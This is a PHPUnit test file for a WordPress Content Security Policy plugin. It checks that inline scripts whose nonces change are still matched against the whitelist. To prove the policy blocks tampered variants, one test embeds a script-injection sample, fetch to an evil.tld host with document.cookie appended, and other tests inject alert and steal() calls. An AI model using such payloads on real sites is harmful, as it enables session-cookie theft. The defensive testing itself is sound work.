<?php declare(strict_types=1);
/**
 * Normalized hashes of the inline contents (option normalize_tokens, DB version 1.2, plugin 1.4.0).
 *
 * Many inline scripts of WordPress contain a nonce (10 hexadecimal characters, changed every
 * 12 hours and at every login) or a time: a whitelisted script was blocked when its nonce
 * changed, until three variants were captured and clustered. The tokens that are a whole
 * string between quotes are replaced before comparing: a variant is allowed by the normalized
 * hash of the whitelisted row, and the capture records it as an occurrence of that row.
 */

use NUNIL\Nunil_Lib_Db as DB;
use NUNIL\Nunil_Lib_Utils as Utils;
use NUNIL\publc\No_Unsafe_Inline_Public as Nunil_Public;

final class Nunil_Normalize_TokensTest extends \WP_UnitTestCase {

	/**
	 * Values of $_SERVER changed by the tests.
	 *
	 * @var array<string, mixed>
	 */
	private $server = array();

	/**
	 * The policy sent by the plugin.
	 *
	 * @var string
	 */
	private $csp = '';

	public function set_up(): void {
		parent::set_up();
		foreach ( array( 'HTTP_HOST', 'REQUEST_URI' ) as $key ) {
			$this->server[ $key ] = $_SERVER[ $key ] ?? null;
		}
		\NUNIL\no_unsafe_inline_activate( false );
		$_SERVER['HTTP_HOST']   = 'example.org';
		$_SERVER['REQUEST_URI'] = '/normalize/';
		$options                       = (array) get_option( 'no-unsafe-inline' );
		$options['script-src_enabled'] = 1;
		update_option( 'no-unsafe-inline', $options );
		Utils::reset_normalized_tokens();
	}

	public function tear_down(): void {
		remove_all_filters( 'nunil_output_csp_headers_header_csp' );
		remove_all_filters( 'no_unsafe_inline_normalized_tokens' );
		Utils::reset_normalized_tokens();
		\NUNIL\no_unsafe_inline_deactivate( false );
		foreach ( $this->server as $key => $value ) {
			if ( null === $value ) {
				unset( $_SERVER[ $key ] );
			} else {
				$_SERVER[ $key ] = $value;
			}
		}
		parent::tear_down();
	}

	private static function heartbeat( string $nonce ): string {
		return "\nvar heartbeatSettings = {\"nonce\":\"" . $nonce . "\"};\n//# sourceURL=heartbeat-js-extra\n";
	}

	private static function page( string $body ): string {
		return '<!DOCTYPE html><html><head><title>T</title></head><body>' . $body . '</body></html>';
	}

	private function capture( string $body ): void {
		$capture = new \NUNIL\Nunil_Capture();
		$capture->load_html( self::page( $body ) );
		$capture->capture_tags( \NUNIL\Nunil_Captured_Tags::get_captured_tags() );
		$capture->capture_handlers();
	}

	private function set_option( string $name, $value ): void {
		update_option( 'no-unsafe-inline', array_merge( (array) get_option( 'no-unsafe-inline' ), array( $name => $value ) ) );
	}

	/**
	 * The script-src directive sent for a page, with the inline scripts by hash.
	 *
	 * @param string $body The body of the page.
	 * @return string
	 */
	private function script_src( string $body ): string {
		update_option( 'no-unsafe-inline-tools', array_merge( (array) get_option( 'no-unsafe-inline-tools' ), array( 'enable_protection' => 1 ) ) );
		$this->set_option( 'inline_scripts_mode', 'sha256' );
		wp_cache_flush();
		add_filter(
			'nunil_output_csp_headers_header_csp',
			function ( $csp ) {
				$this->csp = $csp;
				return $csp;
			}
		);
		$public = new Nunil_Public( 'no-unsafe-inline', NO_UNSAFE_INLINE_VERSION );
		$output = $public->filter_final_output( self::page( $body ) );
		$public->output_csp_headers( $output );
		preg_match( '/script-src [^;]*/', $this->csp, $m );
		return $m[0] ?? '';
	}

	private static function hash_source( string $content ): string {
		return "'sha256-" . \NUNIL\Nunil_Capture::calculate_hash( 'sha256', $content, true ) . "'";
	}

	private function count_rows( string $table, string $where = '1=1' ): int {
		global $wpdb;
		// phpcs:ignore WordPress.DB.PreparedSQL.InterpolatedNotPrepared
		return intval( $wpdb->get_var( 'SELECT COUNT(*) FROM ' . $wpdb->prefix . 'nunil_' . $table . ' WHERE ' . $where ) );
	}

	/**
	 * Captures and whitelists a script.
	 *
	 * @param string $script The script.
	 * @return int The ID of its row.
	 */
	private function whitelisted( string $script ): int {
		global $wpdb;
		$this->capture( '<script>' . $script . '</script>' );
		$id = intval( $wpdb->get_var( 'SELECT ID FROM ' . $wpdb->prefix . "nunil_inline_scripts WHERE tagname = 'script' ORDER BY ID DESC LIMIT 1" ) );
		DB::inl_whitelist( strval( $id ) );
		\NUNIL\Nunil_Lib_Utils::set_last_modified( 'inline_scripts' );
		return $id;
	}

	/**
	 * @dataProvider provide_contents
	 */
	public function test_normalize_tokens( string $content, ?string $expected ): void {
		$this->assertSame( $expected, Utils::normalize_tokens( $content ) );
	}

	/**
	 * @return array<string, array{string, string|null}>
	 */
	public function provide_contents(): array {
		$t = Utils::NORMALIZED_TOKEN;
		return array(
			'nonce'                    => array( 'a = {"nonce":"866c57093a"};', 'a = {"nonce":"' . $t . '"};' ),
			'time'                     => array( 'u = {"time":"1798796311","uid":"1"};', 'u = {"time":"' . $t . '","uid":"1"};' ),
			'single quotes'            => array( "n = '866c57093a';", "n = '" . $t . "';" ),
			'two tokens'               => array( '["866c57093a","0123456789"]', '["' . $t . '","' . $t . '"]' ),
			'number in the code'       => array( 'x = 1234567890; y = "a";', null ),
			'part of a longer string'  => array( 'u = "https://example.org/?nonce=866c57093a";', null ),
			'longer hexadecimal'       => array( 'h = "866c57093ab";', null ),
			'uppercase hexadecimal'    => array( 'h = "866C57093A";', null ),
			'different quotes'         => array( 'h = "866c57093a\';', null ),
			'escaped quotes'           => array( 's = "{\"nonce\":\"866c57093a\"}";', null ),
			'short number'             => array( 'h = "12345678";', null ),
			'no quotes'                => array( 'h = 866c57093a;', null ),
		);
	}

	public function test_filter_adds_forms_and_ignores_the_unsafe_ones(): void {
		add_filter(
			'no_unsafe_inline_normalized_tokens',
			function ( $forms ) {
				$forms[] = '[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}';
				$forms[] = '.*';
				$forms[] = '(';
				return $forms;
			}
		);
		Utils::reset_normalized_tokens();
		$t = Utils::NORMALIZED_TOKEN;
		$this->assertSame( 'id = "' . $t . '";', Utils::normalize_tokens( 'id = "123e4567-e89b-12d3-a456-426614174000";' ), 'A form added by the filter' );
		$this->assertNull( Utils::normalize_tokens( 'x = "alert(document.cookie)";' ), 'A token has only letters, digits and _+/=-' );
		$this->assertNull( Utils::normalize_tokens( 'x = "a b";' ) );
	}

	public function test_a_variant_of_a_whitelisted_script_is_allowed_after_one_capture(): void {
		$this->whitelisted( self::heartbeat( '866c57093a' ) );

		$variant = self::heartbeat( '9adc57f47e' );
		$this->assertStringContainsString( self::hash_source( $variant ), $this->script_src( '<script>' . $variant . '</script>' ) );
	}

	public function test_the_variant_is_not_added_to_the_database(): void {
		$this->set_option( 'add_wl_by_cluster_to_db', 1 );
		$this->whitelisted( self::heartbeat( '866c57093a' ) );
		$rows = $this->count_rows( 'inline_scripts' );

		$variant = self::heartbeat( '9adc57f47e' );
		$this->script_src( '<script>' . $variant . '</script>' );
		$this->assertSame( $rows, $this->count_rows( 'inline_scripts' ) );
	}

	public function test_a_variant_with_other_code_is_not_allowed(): void {
		$this->whitelisted( self::heartbeat( '866c57093a' ) );

		foreach ( array(
			"\nvar heartbeatSettings = {\"nonce\":\"9adc57f47e\"};fetch(\"//evil.tld/\"+document.cookie);\n//# sourceURL=heartbeat-js-extra\n",
			"\nvar heartbeatSettings = {\"nonce\":\"9adc57f47e\"+alert(1)};\n//# sourceURL=heartbeat-js-extra\n",
			"\nvar heartbeatSettings = {\"nonce\":\"https://evil.tld/\"};\n//# sourceURL=heartbeat-js-extra\n",
		) as $attack ) {
			$this->assertStringNotContainsString( self::hash_source( $attack ), $this->script_src( '<script>' . $attack . '</script>' ), $attack );
		}
	}

	public function test_a_variant_of_a_script_not_whitelisted_is_not_allowed(): void {
		$this->capture( '<script>' . self::heartbeat( '866c57093a' ) . '</script>' );

		$variant = self::heartbeat( '9adc57f47e' );
		$this->assertStringNotContainsString( self::hash_source( $variant ), $this->script_src( '<script>' . $variant . '</script>' ) );
	}

	public function test_without_the_option_the_variant_is_not_allowed_and_gets_its_row(): void {
		$this->set_option( 'normalize_tokens', 0 );
		$this->whitelisted( self::heartbeat( '866c57093a' ) );

		$variant = self::heartbeat( '9adc57f47e' );
		$this->assertStringNotContainsString( self::hash_source( $variant ), $this->script_src( '<script>' . $variant . '</script>' ) );

		$this->capture( '<script>' . $variant . '</script>' );
		$this->assertSame( 2, $this->count_rows( 'inline_scripts', "tagname = 'script'" ) );
	}

	public function test_the_capture_records_a_variant_as_an_occurrence_of_its_row(): void {
		$id = $this->whitelisted( self::heartbeat( '866c57093a' ) );

		$_SERVER['REQUEST_URI'] = '/another-page/';
		$this->capture( '<script>' . self::heartbeat( '9adc57f47e' ) . '</script>' );

		$this->assertSame( 1, $this->count_rows( 'inline_scripts', "tagname = 'script'" ) );
		$this->assertSame( 2, $this->count_rows( 'occurences', "dbtable = 'inline_scripts' AND itemid = " . $id ) );
	}

	public function test_event_handlers_are_normalized_too(): void {
		global $wpdb;
		$this->capture( '<button id="b" onclick="save(&quot;866c57093a&quot;)">S</button>' );
		$id = intval( $wpdb->get_var( 'SELECT ID FROM ' . $wpdb->prefix . 'nunil_event_handlers LIMIT 1' ) );
		DB::evh_whitelist( strval( $id ) );
		\NUNIL\Nunil_Lib_Utils::set_last_modified( 'event_handlers' );

		$this->capture( '<button id="b" onclick="save(&quot;9adc57f47e&quot;)">S</button>' );
		$this->assertSame( 1, $this->count_rows( 'event_handlers' ), 'The variant is an occurrence of the row' );

		$dom    = new \NUNIL\Nunil_Manipulate_DOM();
		$decide = new ReflectionMethod( $dom, 'decide' );
		nunil_test_accessible( $decide );
		$decision = $decide->invoke( $dom, 'save("9adc57f47e")', 'button', 'onclick', true );
		$this->assertTrue( $decision['allowed'] );
		$decision = $decide->invoke( $dom, 'save("9adc57f47e");steal()', 'button', 'onclick', true );
		$this->assertFalse( $decision['allowed'] );
	}

	public function test_the_update_to_db_version_1_2_fills_the_normalized_hashes(): void {
		global $wpdb;
		$this->capture( '<script>' . self::heartbeat( '866c57093a' ) . '</script><script>var plain = 1;</script>' );
		$wpdb->query( 'UPDATE ' . $wpdb->prefix . 'nunil_inline_scripts SET normalized_sha256 = NULL' );
		update_option( 'no-unsafe-inline_db_version', '1.1' );
		$this->assertFalse( DB::norm_ready() );

		delete_option( 'no-unsafe-inline_db_upgrading' );
		DB::maybe_upgrade_db();

		$this->assertSame( NO_UNSAFE_INLINE_DB_VERSION, get_option( 'no-unsafe-inline_db_version' ) );
		$this->assertTrue( DB::norm_ready() );
		$this->assertSame( DB::normalized_hash( self::heartbeat( '9adc57f47e' ), true ), $wpdb->get_var( 'SELECT normalized_sha256 FROM ' . $wpdb->prefix . "nunil_inline_scripts WHERE script LIKE '%heartbeat%'" ) );
		$this->assertNull( $wpdb->get_var( 'SELECT normalized_sha256 FROM ' . $wpdb->prefix . "nunil_inline_scripts WHERE script LIKE '%plain%'" ), 'No tokens, no normalized hash' );
	}

	public function test_option_default_update_and_sanitization(): void {
		$this->assertSame( 1, ( (array) get_option( 'no-unsafe-inline' ) )['normalize_tokens'], 'Enabled on activation' );

		$plugin = new \NUNIL\includes\No_Unsafe_Inline();
		$admin  = new \NUNIL\admin\No_Unsafe_Inline_Admin( $plugin->get_plugin_name(), $plugin->get_version(), $plugin->get_managed_directives() );
		$options = (array) get_option( 'no-unsafe-inline' );
		unset( $options['normalize_tokens'] );
		update_option( 'no-unsafe-inline', $options );
		$admin->add_new_options( '1.4.0', '1.3.1' );
		$this->assertSame( 1, ( (array) get_option( 'no-unsafe-inline' ) )['normalize_tokens'], 'Added by the update from 1.3.x' );

		$this->set_option( 'normalize_tokens', 0 );
		$admin->add_new_options( '1.4.0', '1.3.1' );
		$this->assertSame( 0, ( (array) get_option( 'no-unsafe-inline' ) )['normalize_tokens'], 'An existing value is kept' );

		$input = (array) get_option( 'no-unsafe-inline' );
		$input['normalize_tokens'] = 'on';
		$this->assertSame( 1, $admin->sanitize_options( $input )['normalize_tokens'] );
		unset( $input['normalize_tokens'] );
		$this->assertSame( 0, $admin->sanitize_options( $input )['normalize_tokens'], 'Unchecked' );
	}

	public function test_the_toggle_shows_the_default_when_the_option_is_missing(): void {
		$plugin  = new \NUNIL\includes\No_Unsafe_Inline();
		$admin   = new \NUNIL\admin\No_Unsafe_Inline_Admin( $plugin->get_plugin_name(), $plugin->get_version(), $plugin->get_managed_directives() );
		$options = (array) get_option( 'no-unsafe-inline' );
		unset( $options['normalize_tokens'], $options['admin_nonces'] );
		update_option( 'no-unsafe-inline', $options );
		foreach ( array( 'normalize_tokens', 'admin_nonces' ) as $name ) {
			ob_start();
			$admin->print_toggle_option(
				array(
					'option_name' => $name,
					'label'       => 'L',
					'default'     => 1,
				)
			);
			$this->assertStringContainsString( 'checked', (string) ob_get_clean(), $name . ': enabled when missing, as the plugin uses it' );
		}
		ob_start();
		$admin->print_toggle_option(
			array(
				'option_name' => 'normalize_tokens',
				'label'       => 'L',
			)
		);
		$this->assertStringNotContainsString( 'checked', (string) ob_get_clean(), 'Without default: unchecked' );
	}

	public function test_schema_has_the_normalized_column(): void {
		$this->assertSame( array(), DB::check_schema() );
	}
}
